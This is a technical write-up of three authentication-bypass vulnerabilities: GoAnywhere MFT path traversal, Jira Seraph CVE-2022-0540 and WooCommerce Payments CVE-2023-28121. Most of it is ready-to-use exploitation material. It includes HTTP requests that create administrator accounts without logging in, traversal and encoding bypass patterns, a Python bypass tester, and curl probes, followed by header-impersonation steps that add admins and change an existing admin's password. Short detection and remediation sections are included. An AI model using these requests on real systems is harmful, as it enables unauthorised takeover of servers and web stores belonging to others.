# Authentication Filter Bypass CVEs

Three distinct CVEs share common root cause: authentication filters inspecting request URL using different representation than routing/dispatcher layer, creating gap where certain URL forms bypass auth check but still route to protected functionality.

---

## GoAnywhere MFT: Path Traversal Bypass in SecurityFilter

Researcher: Viettel Cybersecurity, 2023–2024
Application: GoAnywhere MFT (Managed File Transfer) by Fortra
Impact: Pre-authentication admin account creation → full server compromise
Related: Exploited by Cl0P ransomware group in 2023

### Root Cause

`com.linoma.dpa.security.SecurityFilter.doFilter` performs access control by comparing **raw relative URI** against blocklist stored in `security-config.xml`:

```java
// Simplified pseudocode
String uri = request.getRequestURI();  // e.g., "/wizard/InitialAccountSetup.xhtml"
String action = urlAuthorizationCache.getAction(uri);  // exact string match lookup
if (action.equals("DENY")) {
    redirect to login;
}
```

URI compared as-is, without path normalization. Traversal sequence `/a/../wizard/InitialAccountSetup.xhtml` resolves to same resource but fails exact string comparison against blocklisted path.

Two bypass points:
- **Main `SecurityFilter`**: blocklist uses exact URI comparison → bypassed w/ `/a/../targetpath`
- **`WebClientSecurityFilter`**: uses `startsWith()` for access control → also bypassed w/ `../` traversal

### Target Endpoint

`/wizard/InitialAccountSetup.xhtml` is first-time setup page. Once admin is configured, `SecurityFilter` blocks access:

```java
if (uri.equals("/wizard/InitialAccountSetup.xhtml") && adminExists()) {
    block();
}
```

Bypass: access via `/a/../wizard/InitialAccountSetup.xhtml` — URI never matches blocklist entry.

### JSF ViewState Extraction (Pre-Auth)

GoAnywhere uses JSF. POST requests require `viewstate` token from prior GET. Adding `Faces-Request: partial/ajax` header triggers partial rendering, returning valid `viewstate` without rendering all components:

```http
GET /goanywhere/a/../wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com
Faces-Request: partial/ajax
```

### Admin Account Creation (Pre-Auth)

```http
POST /goanywhere/a/../wizard/InitialAccountSetup.xhtml HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

javax.faces.ViewState=TOKEN&
username=attacker&
password=P%40ssw0rd%21&
email=attacker%40evil.com&
role=SYSADMIN&
...
```

### URL Bypass Patterns

```
# Basic path traversal bypass
/goanywhere/a/../wizard/InitialAccountSetup.xhtml

# General bypass for any protected path
/goanywhere/a/../<protected-path>

# Variants
/x/../protected
/a/b/../../protected
/%2e%2e/protected          (URL-encoded dot-dot)
/%252e%252e/protected      (double-encoded)
/./protected               (single dot)
```

### Generic Test Script

```python
import requests

def test_path_traversal_bypass(base_url, protected_path):
    r1 = requests.get(f"{base_url}{protected_path}", allow_redirects=False)
    r2 = requests.get(f"{base_url}/x/../{protected_path.lstrip('/')}", allow_redirects=False)

    print(f"Normal: {r1.status_code} → {r1.headers.get('Location', 'no redirect')}")
    print(f"Bypass: {r2.status_code}")
    if r1.status_code in (302, 401, 403) and r2.status_code == 200:
        print("BYPASS CONFIRMED")
```

### Detection

```bash
grep -E "/[a-z]+/\.\./[a-z]" access.log
grep "/../" access.log
```

### Remediation

```java
// Normalize URIs before comparison
String normalizedUri = Paths.get(request.getRequestURI()).normalize().toString();
String action = urlAuthorizationCache.getAction(normalizedUri);
```

- Use allowlists instead of blocklists
- Avoid `startsWith()` for path-based access control
- Delegate path normalization to servlet container

---

## Jira Seraph: Semicolon Path Parameter Bypass (CVE-2022-0540)

CVE: CVE-2022-0540
Fixed: Jira 8.20.6 and 8.13.18

### Overview

Single semicolon (`;`) appended to Jira action URLs bypasses Seraph authentication filter while WebWork dispatcher still resolves and executes action. Exploits inconsistency between `getRequestURI()` (used by Seraph for auth checks) and `getServletPath()` (used by dispatcher for action routing).

### Root Cause: `getRequestURI()` vs `getServletPath()` Difference

| Method | Returns | Includes path parameters (`;`) |
|--------|---------|-------------------------------|
| `getRequestURI()` | Full URI string | Yes |
| `getServletPath()` | Servlet-mapped path | No |

With URL `https://jira.target.example.com/secure/AdminAction.jspa;`:
- Seraph sees `AdminAction.jspa;` → no match in actionMapper → no auth required
- WebWork sees `AdminAction.jspa` (semicolon stripped) → resolves action successfully

### Bypass Condition

Only works when `roles-required` is set on **parent WebWork element** (inherited), NOT on individual `<action>` element AND action is NOT annotated w/ `@WebSudoRequired`.

### Bypass URL Pattern

```
https://jira.target.example.com/secure/path/VulnerableAction.jspa;
```

### Testing

```bash
# Enumerate Jira version
curl -s https://jira.target.example.com/rest/api/2/serverInfo | jq '.version'
# Affected: < 8.20.6 or < 8.13.18

curl -v "https://jira.target.example.com/secure/AdminConfigurationAction.jspa;"
curl -v "https://jira.target.example.com/secure/InsightPluginShowGeneralConfiguration.jspa;"
```

### Affected Plugins and Impact

| Plugin | Impact via CVE-2022-0540 |
|--------|--------------------------|
| WBS Gantt-Chart for Jira | Pre-auth RCE via BeanShell |
| Insight - Asset Management | View/change configuration; RCE via Groovy whitelist |
| sumUp for Jira | Stored XSS via template injection |
| SQL+JQL Driver | SQL Injection |

### Notes

- Semicolon trick exploits Java servlet path parameter parsing — standard HTTP spec feature (RFC 2396)
- Only affects actions where auth is inherited from parent WebWork element, not explicitly declared
- `@WebSudoRequired` annotation blocks exploitation even when Seraph is bypassed

---

## WooCommerce Payments: X-WCPAY-PLATFORM-CHECKOUT-USER Header Impersonation (CVE-2023-28121)

CVE: CVE-2023-28121
Affected versions: WooCommerce Payments < 5.6.2
Active installations affected: 600,000+
Status: Massively exploited in wild; patch immediately

### Overview

Unauthenticated attacker impersonates any user — including administrators — by adding `X-WCPAY-PLATFORM-CHECKOUT-USER` HTTP header w/ target user ID. Plugin's `determine_current_user_for_platform_checkout()` reads this header and returns specified user ID as authenticated user w/ no additional validation. Discovered via patch diffing.

### Vulnerable Code Path

1. WooCommerce Payments hooks into WordPress's `determine_current_user` filter
2. `determine_current_user_for_platform_checkout()` checks for `X-WCPAY-PLATFORM-CHECKOUT-USER` header
3. If present + contains numeric user ID → that user ID returned as current user
4. No HMAC, no signature, no token validation — header value trusted directly

### Why User ID 1 → Admin

WordPress assigns user ID 1 to first registered user, almost always site administrator. Admin impersonation → install plugins (RCE), modify theme files (RCE), create additional admin accounts, access all WooCommerce data.

### Exploitation

**Step 1: Confirm WooCommerce Payments Is Installed**

```bash
curl -s "https://target.example.com/wp-content/plugins/woocommerce-payments/readme.txt" | head -20
curl -s "https://target.example.com/" | grep -i "wcpay"
```

**Step 2: Verify Admin Impersonation**

```http
GET /wp-json/wp/v2/users/me HTTP/1.1
Host: target.example.com
X-WCPAY-PLATFORM-CHECKOUT-USER: 1

HTTP/1.1 200 OK
{
  "id": 1,
  "name": "admin",
  "roles": ["administrator"],
  ...
}
```

**Step 3: Create New Admin Account**

```http
POST /wp-json/wp/v2/users HTTP/1.1
Host: target.example.com
X-WCPAY-PLATFORM-CHECKOUT-USER: 1
Content-Type: application/json

{
  "username": "attacker",
  "password": "P@ssw0rd123!",
  "email": "attacker@evil.com",
  "roles": ["administrator"]
}
```

**Step 4: Additional Privilege Actions**

```http
# Change existing admin password
POST /wp-json/wp/v2/users/1 HTTP/1.1
Host: target.example.com
X-WCPAY-PLATFORM-CHECKOUT-USER: 1
Content-Type: application/json

{"password": "NewP@ssw0rd!"}
```

### Reconnaissance

```bash
# Identify vulnerable version (affected: < 5.6.2)
curl -s "https://target.example.com/wp-content/plugins/woocommerce-payments/readme.txt" | grep "Stable tag"

# WordPress REST API user enumeration
curl -s "https://target.example.com/wp-json/wp/v2/users" | python3 -m json.tool

# Quick vulnerability check
curl -s -H "X-WCPAY-PLATFORM-CHECKOUT-USER: 1" "https://target.example.com/wp-json/wp/v2/users/me"
# If response contains admin user info → vulnerable
```

### Notes

- Completely unauthenticated — no prior access, credentials, or session required
- Header name `X-WCPAY-PLATFORM-CHECKOUT-USER` specific to "platform checkout" feature
- User ID 1 = default admin in WordPress — enumerate `/wp-json/wp/v2/users` first to confirm
- Some WAFs don't inspect custom `X-` headers
- Discovered via patch diffing: comparing git diff between vulnerable version and patched `5.6.2` release revealed added authentication validation
